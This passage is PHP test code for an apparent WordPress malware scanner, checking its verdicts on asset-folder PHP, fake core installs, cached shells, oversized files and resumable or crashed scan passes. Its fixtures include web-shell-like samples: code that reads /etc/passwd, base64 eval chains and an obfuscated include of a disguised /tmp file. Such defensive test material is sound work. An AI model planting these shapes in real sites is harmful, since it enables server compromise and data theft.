			&& $over['counts'] === ['urgent' => 1, 'high' => 201, 'info' => 1]
			&& $over['truncated'] === ['urgent' => 0, 'high' => 2, 'info' => 1];
	}
	
	/**
	 * RULE: an asset folder is one named for assets that holds at least one
	 * asset, and everything below it is in it: PHP that runs in a new
	 * subfolder of a theme's images is asset_php, and listing stubs beside
	 * the images, however many, change nothing. A package whose own directory
	 * bears an asset's name is no asset folder of itself. Falsify: judge each
	 * directory by its own listing (the subfolder reads clean); count stubs as
	 * PHP against the images (three stubs clear the folder); let the package's
	 * own directory count (a plugin named images is all asset_php).
	 */
	public function anAssetFolderReachesItsSubfoldersAndIgnoresStubs(): bool
	{
		$theme = $this->roots['themes'] . '/agency/images';
		$runs = "<?php echo 1; file_put_contents('a', 'b');";
		$this->write($theme . '/logo.png', "\x89PNG");
		$this->write($theme . '/a.png', "\x89PNG");
		$this->write($theme . '/up.php', $runs);
		$this->write($theme . '/cache/up.php', $runs);
		
		foreach(['x1.php', 'x2.php', 'x3.php'] as $stub)
		{
			$this->write($theme . '/' . $stub, '<?php // Silence is golden.');
		}
		
		$this->write($this->roots['plugins'] . '/images/images.php', $runs);
		$this->write($this->roots['plugins'] . '/images/banner.png', "\x89PNG");
		$walked = $this->walk($this->noStore(), ['themes', 'plugins']);
		
		return $this->verdicts($walked, 'agency/images/up.php') === ['asset_php high']
			&& $this->verdicts($walked, 'agency/images/cache/up.php') === ['asset_php high']
			&& $this->verdicts($walked, 'agency/images/x1.php') === []
			&& $this->verdicts($walked, 'images/images.php') === [];
	}
	
	/**
	 * RULE: a bounded walk continues where the last pass stopped: each pass
	 * reads at most its names, hands the next pass the path it stopped after,
	 * and a later pass reaches the shell no single pass could; the stop is
	 * named first in scan.skipped even when fifty skipped directories
	 * filled it, and the report's scan.bounded says what was read, from where
	 * and where the next pass starts; a resumed pass reads none of the files
	 * that came before its place again. Falsify: start every pass from the
	 * top (the shell is never reached); append the stop to a full skipped
	 * list (it is dropped); read the files before the place again (a pass
	 * reads more than its names).
	 */
	public function aBoundedWalkResumesWhereItStopped(): bool
	{
		$cache = $this->roots['content'] . '/cache';
		
		foreach(range(1, 30) as $page)
		{
			$this->write($cache . '/pages/p' . str_pad((string)$page, 2, '0', STR_PAD_LEFT) . '/index.html', 'x');
		}
		
		$this->write($cache . '/aa/deep.php', "<?php echo file_get_contents('/etc/passwd');");
		
		foreach(range(1, 55) as $index)
		{
			mkdir($this->roots['content'] . '/nm-' . $index . '/node_modules', 0700, true);
		}
		
		$resume = [];
		$passes = [];
		$found = 0;
		
		foreach(range(1, 12) as $pass)
		{
			$walked = $this->walk($this->noStore(), ['content'], [], ['cache_entries' => 10], $resume);
			$passes[] = $walked;
			$resume = $walked['resume_next'] ?? [];
			
			if($this->verdicts($walked, 'cache/aa/deep.php') === ['cache_php high'])
			{
				$found = $pass;
				
				break;
			}
		}
		
		$first = $passes[0];
		$report = $this->scanner($this->noStore())->report($first, 'wordpress/test');
		$bounded = $report['scan']['bounded']['cache'] ?? [];
		
		foreach($passes as $walked)
		{
			if(($walked['bounded']['cache']['read'] ?? 99) > 10 || $walked['areas']['content']['files'] > 10)
			{
				return false;
			}
		}
		
		return $found > 1
			&& str_starts_with($first['skipped'][0] ?? '', 'content:cache')
			&& count($first['skipped']) <= 50
			&& ($bounded['read'] ?? 0) === 10
			&& ($bounded['limit'] ?? 0) === 10
			&& ($bounded['from'] ?? null) === ''
			&& ($bounded['next'] ?? '') !== ''
			&& ($passes[1]['bounded']['cache']['from'] ?? '') === ($bounded['next'] ?? 'x');
	}
	
	/**
	 * RULE: a PHP file no list vouches for is read up to four mebibytes, so a
	 * shape past the first mebibyte of a theme's functions.php is found; one
	 * larger than that is read that far and listed as oversize_php (info),
	 * since the rest goes unjudged. Falsify: stop at one mebibyte (the shape
	 * is never read); pass over the large file in silence.
	 */
	public function aLargeFileIsReadFarAndTheRestIsNamed(): bool
	{
		$theme = $this->roots['themes'] . '/agency';
		$this->write($theme . '/functions.php', "<?php\n/*\n" . str_repeat('x', 1100000) . "\n*/\n@include \"\\057tmp\\057.sess_a1b2.ico\";\n");
		$this->write($theme . '/inc/big.php', "<?php\n\$a = '" . str_repeat('y', 5000) . "';\n");
		$walked = $this->walk($this->noStore(), ['themes']);
		$small = $this->walk($this->noStore(), ['themes'], [], ['code_bytes' => 4096]);
		
		return $this->verdicts($walked, 'agency/functions.php') === ['include_foreign urgent']
			&& $this->verdicts($walked, 'agency/inc/big.php') === []
			&& $this->verdicts($small, 'agency/inc/big.php') === ['oversize_php info']
			&& in_array('oversize_php info', $this->verdicts($small, 'agency/functions.php'), true);
	}
	
	/**
	 * RULE: a WordPress install in a folder is one with its core files, not
	 * directories of the right names: a wp-login.php beside empty wp-admin
	 * and wp-includes is mimic_core, and so is one beside directories named
	 * wp-settings.php and wp-includes/version.php, or beside wp-settings.php
	 * alone; beside both files it is the install's own. Falsify: ask only
	 * whether the paths exist (the copy beside the two directories reads
	 * clean); ask for wp-settings.php alone (the copy beside it reads clean).
	 */
	public function aWordPressInstallIsKnownByItsFiles(): bool
	{
		$this->write($this->root . '/old/wp-login.php', "<?php echo 1;");
		mkdir($this->root . '/old/wp-admin', 0700, true);
		mkdir($this->root . '/old/wp-includes', 0700, true);
		$this->write($this->root . '/blog/wp-login.php', "<?php echo 1;");
		$this->write($this->root . '/blog/wp-settings.php', "<?php echo 1;");
		$this->write($this->root . '/blog/wp-includes/version.php', "<?php \$wp_version = '6.0';");
		mkdir($this->root . '/blog/wp-admin', 0700, true);
		$this->write($this->root . '/named/wp-login.php', "<?php echo 1;");
		mkdir($this->root . '/named/wp-settings.php', 0700, true);
		mkdir($this->root . '/named/wp-includes/version.php', 0700, true);
		$this->write($this->root . '/half/wp-login.php', "<?php echo 1;");
		$this->write($this->root . '/half/wp-settings.php', "<?php echo 1;");
		$walked = $this->walk($this->noStore(), ['root']);
		
		return $this->verdicts($walked, 'old/wp-login.php') === ['mimic_core high']
			&& $this->verdicts($walked, 'named/wp-login.php') === ['mimic_core high']
			&& $this->verdicts($walked, 'half/wp-login.php') === ['mimic_core high']
			&& $this->verdicts($walked, 'blog/wp-login.php') === [];
	}
	
	/**
	 * RULE: before a large file is judged its name alone is handed to the
	 * checkpoint — area, path and size, nothing of the pass — and once it is
	 * judged the checkpoint is cleared. A chunk that dies judging it leaves
	 * that name; the next chunk, resumed from the pass as the last chunk
	 * began it with the name beside it, names the file scan_crash (high) and
	 * walks on without it, every other file reported once. A chunk that dies
	 * on a later file leaves no name and blames none. Falsify: hand the
	 * checkpoint the whole pass (the marker carries more than the file);
	 * resume without passing over the named file (it is judged again); leave
	 * the name once the file is judged (the later death is blamed on it).
	 */
	public function aFileThatKillsTheScanIsNamedNotJudgedAgain(): bool
	{
		$theme = $this->roots['themes'] . '/agency/inc';
		$this->write($theme . '/a.php', "<?php\n@eval(base64_decode('ZWNobyAxOw=='));\n");
		$this->write($theme . '/boom.php', "<?php\n\$a = '" . str_repeat('y', 2048) . "';\n");
		$this->write($theme . '/z.php', "<?php\n@eval(base64_decode('ZWNobyAxOw=='));\n");
		$scan = $this->dying();
		$marks = [];
		$scan->checkpoint = static function(?array $judging) use (&$marks): void
		{
			$marks[] = $judging;
		};
		$begun = $this->begun($scan, ['themes']);
		
		try
		{
			$scan->advance($begun, self::PASS_MS);
			
			return false;
		}
		catch(RuntimeException)
		{
			// the chunk died; the pass as it began and the name are all the next one has
		}
		
		$named = end($marks);
		
		if(is_array($named) === false || array_keys($named) !== ['area', 'path', 'size'] || str_ends_with((string)$named['path'], '/boom.php') === false)
		{
			return false;
		}
		
		$walked = $scan->advance($begun + ['judging' => $named], self::PASS_MS);
		// the name is the stored option's, read as data: an area the pass has not is the root's
		$stray = $scan->advance(['phases' => []] + $begun + ['judging' => ['area' => 'nowhere', 'path' => '/x.php']], self::PASS_MS);
		
		if(($walked['done'] === true
			&& $this->verdicts($stray, '/x.php') === ['scan_crash high']
			&& $this->verdicts($walked, 'agency/inc/boom.php') === ['scan_crash high']
			&& $this->verdicts($walked, 'agency/inc/a.php') === ['eval_chain high']
			&& $this->verdicts($walked, 'agency/inc/z.php') === ['eval_chain high']) === false)
		{
			return false;
		}
		
		// a chunk that dies after the large file was judged: a subdirectory is walked after its parent's files, in any file system's order
		$this->write($theme . '/later/last.php', "<?php\n@eval(base64_decode('ZWNobyAxOw=='));\n");
		$marks = [];
		$scan->dies = '/later/last.php';
		$begun = $this->begun($scan, ['themes']);
		
		try
		{
			$scan->advance($begun, self::PASS_MS);
			
			return false;
		}
		catch(RuntimeException)
		{
			// the chunk died on later/last.php, past boom.php
		}
		
		if(end($marks) !== null || count($marks) !== 2)
		{
			return false;
		}
		
		$scan->dies = '';
		$walked = $scan->advance($begun, self::PASS_MS);
		
		return $walked['done'] === true
			&& $this->verdicts($walked, 'agency/inc/boom.php') === []
			&& $this->verdicts($walked, 'agency/inc/a.php') === ['eval_chain high']
			&& $this->verdicts($walked, 'agency/inc/z.php') === ['eval_chain high']
			&& $this->verdicts($walked, 'agency/inc/later/last.php') === ['eval_chain high'];
	}
	
	/**
	 * RULE: the database's checks are named to the checkpoint like a large
	 * file and cleared once they ran: a chunk that dies in them leaves them
	 * named, and the next chunk names them scan_crash (high) and finishes the
	 * pass without reading them again; a chunk that dies after them, in the
	 * posture, leaves no name, so the next one reads them again and keeps
	 * their findings. Falsify: no name before the checks (the dead chunk
	 * leaves nothing); read them again on recovery (they run twice); leave
	 * the name once they ran (the posture's death is blamed on them and their
	 * findings are lost).
	 */
	public function aDatabaseThatKillsTheScanIsNamedNotReadAgain(): bool
	{
		$scan = $this->dying();
		$marks = [];
		$scan->checkpoint = static function(?array $judging) use (&$marks): void
		{
			$marks[] = $judging;
		};
		$scan->dies = 'database';
		$begun = $this->begun($scan, [Database::AREA, 'posture']);
		
		try
		{
			$scan->advance($begun, self::PASS_MS);
			
			return false;
		}
		catch(RuntimeException)
		{
			// the chunk died in the checks
		}
		
		if((end($marks)['path'] ?? '') !== 'checks')
		{
			return false;
		}
		
		$scan->dies = '';
		$walked = $scan->advance($begun + ['judging' => end($marks)], self::PASS_MS);
		
		if(($walked['done'] === true && $scan->runs === 1 && $this->verdicts($walked, 'checks') === ['scan_crash high']) === false)
		{
			return false;
		}
		
		// the checks ran, the posture after them died
		$marks = [];
		$scan->runs = 0;
		$scan->dies = 'posture';
		$begun = $this->begun($scan, [Database::AREA, 'posture']);
		
		try
		{
			$scan->advance($begun, self::PASS_MS);
			
			return false;
		}
		catch(RuntimeException)
		{
			// the chunk died after the checks
		}
		
		$scan->dies = '';
		$walked = $scan->advance($begun + (is_array(end($marks)) ? ['judging' => end($marks)] : []), self::PASS_MS);
		
		return end($marks) === null
			&& $walked['done'] === true
			&& $scan->runs === 2
			&& $this->verdicts($walked, 'checks') === []
			&& $this->verdicts($walked, 'options/x') === ['option_code high'];
	}
	
	/**
	 * RULE: a chunk keeps to its deadline between files, not only between
	 * directories: a directory of slow files is judged across chunks, the
	 * directory going back on the walk with the names it has judged, and
	 * every file is judged once. Falsify: check the deadline between
	 * directories alone (one chunk judges the whole directory).
	 */
	public function aChunkStopsBetweenFilesAtItsDeadline(): bool
	{
		foreach(range(1, 5) as $index)
		{
			$this->write($this->roots['themes'] . '/agency/inc/f' . $index . '.php', '<?php echo ' . $index . ';');
		}
		
		$scan = $this->dying();
		$scan->slow = 40_000;
		$state = $this->begun($scan, ['themes']);
		$chunks = 0;
		
		while($state['done'] === false && $chunks < 20)
		{
			$state = $scan->advance($state, 50);
			$chunks++;
		}
		
		// counted in the order they were judged, which is the file system's
		$judged = array_count_values(array_map('basename', $scan->judged));
		ksort($judged, SORT_STRING);
		
		return $state['done'] === true
			&& $chunks >= 3
			&& $judged === ['f1.php' => 1, 'f2.php' => 1, 'f3.php' => 1, 'f4.php' => 1, 'f5.php' => 1];
	}
	
	/**
	 * RULE: a pass that does not reach the part of a bounded walk where an
	 * earlier pass found something reads those files again before the
	 * database, so its report still carries every finding it knows — the
	 * console takes what a complete report leaves out for gone — and counts
	 * them in `rechecked`; a file gone or cleaned since is gone from the
	 * report too, and is not read again after. Falsify: read only what the
	 * walk reaches (the shell drops out of the next pass's report while it
	 * is still there); carry the finding without reading the file (the
	 * deleted shell stays listed).
	 */
	public function aFindingBeyondThisPassIsReadAgain(): bool
	{
		$cache = $this->roots['content'] . '/cache';
		
		foreach(range(1, 30) as $page)
		{
			$this->write($cache . '/pages/p' . str_pad((string)$page, 2, '0', STR_PAD_LEFT) . '/index.html', 'x');
		}
		
		$this->write($cache . '/aa/deep.php', "<?php echo file_get_contents('/etc/passwd');");
		$areas = ['content', 'recheck'];
		$limits = ['cache_entries' => 10];
		$resume = [];
		$found = null;
		
		foreach(range(1, 12) as $pass)
		{
			$walked = $this->walk($this->noStore(), $areas, [], $limits, $resume);
			$resume = $walked['resume_next'] ?? [];
			
			if($this->verdicts($walked, 'cache/aa/deep.php') !== [])
			{
				$found = $walked;
				
				break;
			}
		}
		
		$next = $this->walk($this->noStore(), $areas, [], $limits, $resume);
		$plain = $this->walk($this->noStore(), ['content'], [], $limits, $resume);
		$report = $this->scanner($this->noStore())->report($next, 'wordpress/test');
		// a walk that reaches the file itself reads it once
		$whole = $this->walk($this->noStore(), $areas, [], ['cache_entries' => 1000], $next['resume_next'] ?? []);
		$this->write($cache . '/aa/deep.php', "<?php exit; ?>\n");
		$cleaned = $this->walk($this->noStore(), $areas, [], $limits, $next['resume_next'] ?? []);
		$this->write($cache . '/aa/deep.php', "<?php echo file_get_contents('/etc/passwd');");
		$again = $this->walk($this->noStore(), $areas, [], $limits, $next['resume_next'] ?? []);
		unlink($cache . '/aa/deep.php');
		$gone = $this->walk($this->noStore(), $areas, [], $limits, $again['resume_next'] ?? []);
		
		return $found !== null
			&& $this->verdicts($next, 'cache/aa/deep.php') === ['cache_php high']
			&& $next['areas']['content']['files'] === $plain['areas']['content']['files']
			&& $this->verdicts($whole, 'cache/aa/deep.php') === ['cache_php high']
			&& $whole['rechecked'] === 0
			&& ($report['scan']['rechecked'] ?? 0) >= 1
			&& $report['scan']['complete'] === true
			&& $this->verdicts($cleaned, 'cache/aa/deep.php') === []
			&& $this->verdicts($again, 'cache/aa/deep.php') === ['cache_php high']
			&& $this->verdicts($gone, 'cache/aa/deep.php') === []
			&& ($gone['resume_next']['recheck'] ?? []) === [];
	}
	
	/**
	 * RULE: a pass the plugin's last version stored, without the keys this
	 * one keeps — the bounded walks, the resume points, the poisoned files,
	 * the files to read again — runs on to its end. Falsify: read the new
	 * keys unguarded (the stored pass dies on the first file).
	 */
	public function aPassAnOlderVersionStoredRunsOn(): bool
	{
		$this->write($this->roots['themes'] . '/agency/inc/a.php', "<?php\n@eval(base64_decode('ZWNobyAxOw=='));\n");
		$this->write($this->roots['content'] . '/cache/aa/x.php', "<?php echo file_get_contents('/etc/passwd');");
		$scan = $this->scanner($this->noStore());
		$state = $this->begun($scan, ['themes', 'content']);
		
		$kept = ['bounded', 'resume', 'resume_next', 'poisoned', 'config_read', 'recheck_next', 'recheck_at', 'rechecked',
			'secrets', 'secrets_at'];
		
		foreach($kept as $key)
		{
			unset($state[$key]);
		}
		
		$walked = $scan->advance($state, self::PASS_MS);
		$report = $scan->report($walked, 'wordpress/test');
		
		return $walked['done'] === true
			&& $this->verdicts($walked, 'agency/inc/a.php') === ['eval_chain high']
			&& $this->verdicts($walked, 'cache/aa/x.php') === ['cache_php high']
			&& $report['scan']['complete'] === true;
	}
	
	/** a pass of $scan over $areas alone, as start() begins it */
	protected function begun(
		PluginScan $scan,
		array $areas,
	): array
	{
		$state = $scan->start('manual');
		$state['phases'] = array_values(array_filter($state['phases'], static fn(array $phase): bool => in_array($phase[0], $areas, true)));
		$state['checksums']['core'] = 'unavailable';
		
		return $state;
	}
	
	/**
	 * A scan over the test's tree whose chunks die where a test says: on a
	 * file whose path ends with `dies`, in the database's checks or in the
	 * posture; that judges each file `slow` microseconds and lists it in
	 * `judged`, and whose checks count their runs and find options/x
	 */
	protected function dying(): PluginScan
	{
		return new class(new Config, $this->roots) extends PluginScan
		{
			public string $dies = '/boom.php';
			
			public int $slow = 0;
			
			public int $runs = 0;
			
			/** @var list<string> */
			public array $judged = [];
			
			public function __construct(
				Config $config,
				protected array $tree,
			)
			{
				parent::__construct($config);
			}
			
			public function roots(): array
			{
				return $this->tree;
			}
			
			public function pluginVersions(): array
			{
				return [];
			}
			
			protected function limit(
				string $name,
			): int
			{
				return $name === 'checkpoint_bytes' ? 1024 : parent::limit($name);
			}
			
			protected function inspectCode(
				array &$state,
				string $area,
				string $path,
				array $meta,
				?string $source = null,
			): bool
			{
				// the fatal a real file causes, as a test can raise it
				if($this->dies !== '' && str_ends_with($path, $this->dies))
				{
					throw new RuntimeException('died judging');
				}
				
				$this->judged[] = $path;
				usleep($this->slow);
				
				return parent::inspectCode($state, $area, $path, $meta, $source);
			}
			
			protected function databaseReady(
				array &$state,
			): bool
			{
				return true;
			}
			
			protected function database(
				array &$state,
			): void
			{
				$this->runs++;
				
				if($this->dies === 'database')
				{
					// the fatal a huge table causes, as a test can raise it
					throw new RuntimeException('died reading the database');
				}
				
				$this->finding($state, Database::AREA, 'options/x', 'option_code', self::TIER_HIGH);
			}
			
			protected function posture(
				array &$state,
			): void
			{
				if($this->dies === 'posture')
				{
					throw new RuntimeException('died reading the posture');
				}
			}
		};
	}
	
	/**
	 * RULE: what caching and security plugins write into wp-content beside the
	 * cache reads as their data: Breeze's guarded config, WP-Optimize's
	 * guarded json_decode() config, Cache Enabler's settings array are data
	 * only (inert_php, info), Autoptimize's 404 handler is its own while
	 * Autoptimize is installed, and a dotfile a wp.org plugin's list ships is
	 * verified, never hidden_php; one beside it the list does not name is
	 * hidden_php. Falsify: call data a stranger (the three configs are
	 * content_php); judge a dotfile before its list (the listed file is
	 * hidden_php); take any file of a verified plugin for a listed one (the
	 * unlisted dotfile passes).
	 */
	public function whatPluginsWriteBesideTheCacheIsTheirs(): bool
	{
		$content = $this->roots['content'];
		$this->write($content . '/breeze-config/breeze-config.php', "<?php \n\r defined( 'ABSPATH' ) || exit; \n\r return array (\n  'breeze-active' => '1',\n); \n\r");
		$this->write($content . '/wpo-cache/config/config-example.com.php', "<?php\nif (!defined('ABSPATH')) die('No direct access allowed');\n\n\$GLOBALS['wpo_cache_config'] = json_decode('{\"enable_page_caching\":true}', true);\n");
		$this->write($content . '/settings/cache-enabler/example.com.php', "<?php\n/**\n * The settings file for Cache Enabler.\n */\n\nreturn array (\n  'version' => '1.8.15',\n  'cache_expires' => 0,\n);");
		$this->write($content . '/autoptimize_404_handler.php', "<?php\n\$original_request = strtok(\$_SERVER['REQUEST_URI'], '?');\nheader('HTTP/1.1 410 Gone');\nexit();\n");
		mkdir($this->roots['plugins'] . '/autoptimize', 0700, true);
		$dotfile = "<?php\nnamespace WebSharks;\nfunction load(): void {}\n";
		$this->write($this->roots['plugins'] . '/comet-cache/src/includes/.load.php', $dotfile);
		$this->write($this->roots['plugins'] . '/comet-cache/src/includes/.x.php', '<?php echo 1;');
		$GLOBALS['wp']['api'] = ['files' => ['src/includes/.load.php' => ['md5' => md5($dotfile)]]];
		$walked = $this->walk($this->noStore(), ['content', 'plugins'], ['comet-cache' => '1.0']);
		
		return $this->verdicts($walked, 'breeze-config/breeze-config.php') === ['inert_php info']
			&& $this->verdicts($walked, 'wpo-cache/config/config-example.com.php') === ['inert_php info']
			&& $this->verdicts($walked, 'settings/cache-enabler/example.com.php') === ['inert_php info']
			&& $this->verdicts($walked, 'autoptimize_404_handler.php') === ['dropin info']
			&& $this->verdicts($walked, 'comet-cache/src/includes/.load.php') === []
			&& $this->verdicts($walked, 'comet-cache/src/includes/.x.php') === ['hidden_php high']
			&& $walked['areas']['plugins']['verified'] === 1;
	}
	
	/**
	 * RULE: no class constant, property default or enum case in src names a
	 * T_* constant: PHP works them out at a class's first use, and where it
	 * runs without the tokenizer a T_* name there ends the class for every
	 * caller, the ones that ask for the tokenizer first too. Read off the
	 * tokens of every file; the reader is shown to find them. Falsify: keep
	 * the tokens dataOnly() reads in a class constant — found here.
	 */
	public function noClassConstantNamesATokenizerConstant(): bool
	{
		$src = dirname(__DIR__) . DIRECTORY_SEPARATOR . 'src';
		$src = new RecursiveDirectoryIterator($src, FilesystemIterator::SKIP_DOTS);
		foreach(new RecursiveIteratorIterator($src) as $file)
		{
			$path = (string)$file;
			if(str_ends_with($path, '.php') && self::tokenNamesDeclared((string)file_get_contents($path)) !== [])
			{
				return false;
			}
		}
		$sample = "<?php\nclass A\n{\n\tconst B = [T_STRING, A::class];\n\tprotected array \$c = [\\T_COMMENT];\n"
			. "\tpublic function d(\$e = T_WHITESPACE)\n\t{\n\t\tstatic \$f = [T_ARRAY];\n\t}\n}\n"
			. "enum G: int\n{\n\tcase H = T_LNUMBER;\n}\n\$i = new class\n{\n\tconst J = T_DIR;\n};\n";
		
		return self::tokenNamesDeclared($sample) === ['T_STRING', 'T_COMMENT', 'T_LNUMBER', 'T_DIR'];
	}
	
	/**
	 * The T_* names $source spells directly in a class body, outside any
	 * parentheses: in its constants, property defaults and enum cases. A
	 * method's body, its parameters and an attribute's arguments are left
	 * out: PHP works them out only when they run
	 *
	 * @return list<string>
	 */
	protected static function tokenNamesDeclared(
		string $source,
	): array
	{
		$found = [];
		$depth = 0;
		$parens = 0;
		// the brace depth of each class body open; whether the next `{` opens one
		$bodies = [];
		$opens = false;
		$previous = null;
		foreach(token_get_all($source) as $token)
		{
			$id = is_array($token) ? $token[0] : $token;
			if(in_array($id, [T_WHITESPACE, T_COMMENT, T_DOC_COMMENT], true))
			{
				continue;
			}
			// `A::class` names a class, it opens none
			$names = in_array($id, [T_CLASS, T_TRAIT, T_INTERFACE, T_ENUM], true) && $previous !== T_DOUBLE_COLON;
			$opens = $opens || $names;
			$parens+= match($id)
			{
				'(' => 1,
				')' => -1,
				default => 0,
			};
			if(in_array($id, ['{', T_CURLY_OPEN, T_DOLLAR_OPEN_CURLY_BRACES], true))
			{
				$depth++;
				if($opens && $id === '{')
				{
					$bodies[] = $depth;
					$opens = false;
				}
			}
			if($id === '}')
			{
				// the class body this brace closes
				if($depth === end($bodies))
				{
					array_pop($bodies);
				}
				$depth--;
			}
			$body = $bodies !== [] && end($bodies) === $depth && $parens === 0;
			$text = is_array($token) ? ltrim($token[1], '\\') : '';
			$name = in_array($id, [T_STRING, T_NAME_FULLY_QUALIFIED], true);
			if($body && $name && preg_match('~^T_[A-Z0-9_]+$~', $text) === 1)
			{
				$found[] = $text;
			}
			$previous = $id;
		}
		
		return $found;
	}
}
